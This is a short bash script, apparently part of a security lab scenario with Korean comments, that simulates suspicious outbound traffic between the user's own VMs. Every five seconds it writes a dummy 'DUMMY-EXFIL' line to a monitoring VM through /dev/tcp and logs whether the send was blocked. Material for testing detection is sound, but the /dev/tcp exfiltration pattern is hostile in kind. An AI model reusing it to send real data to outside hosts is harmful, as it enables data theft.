#!/usr/bin/env bash
# S4 모의 "비정상 외부 통신" (본인 VM끼리만). broker-1 VM 안에서 실행합니다.
#   bash ~/fleet/scenarios/s4/fake_exfil.sh <모니터링 VM 사설 IP> [포트=8443]
# 5초마다 가짜 데이터를 보내고 성공/실패를 시각과 함께 출력합니다. Ctrl+C로 종료.
# 실제 비밀값이 아니라 "DUMMY" 문자열만 보냅니다.
target="${1:?모니터링 VM 사설 IP를 주세요}"; port="${2:-8443}"
while true; do
  if timeout 3 bash -c "echo 'DUMMY-EXFIL host=$(hostname) t=$(date -u +%FT%TZ)' > /dev/tcp/$target/$port" 2>/dev/null; then
    echo "$(date +%T) SENT   -> $target:$port"
  else
    echo "$(date +%T) FAILED -> $target:$port (차단됨)"
  fi
  sleep 5
done
